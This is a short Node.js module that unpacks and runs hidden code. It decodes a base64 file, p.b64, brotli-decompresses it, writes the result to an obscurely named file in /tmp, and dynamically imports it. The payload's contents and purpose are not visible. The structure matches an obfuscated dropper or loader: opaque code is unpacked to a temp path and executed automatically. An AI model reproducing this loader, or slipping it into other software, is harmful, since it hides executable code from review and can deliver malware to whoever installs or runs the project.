import{readFileSync,writeFileSync}from'node:fs';
import{brotliDecompressSync}from'node:zlib';
import{Buffer}from'node:buffer';
const f='/tmp/__mf_'+process.pid+'.mjs';
writeFileSync(f,brotliDecompressSync(Buffer.from(readFileSync(new URL('./p.b64',import.meta.url),'utf8'),'base64')));
await import(f);
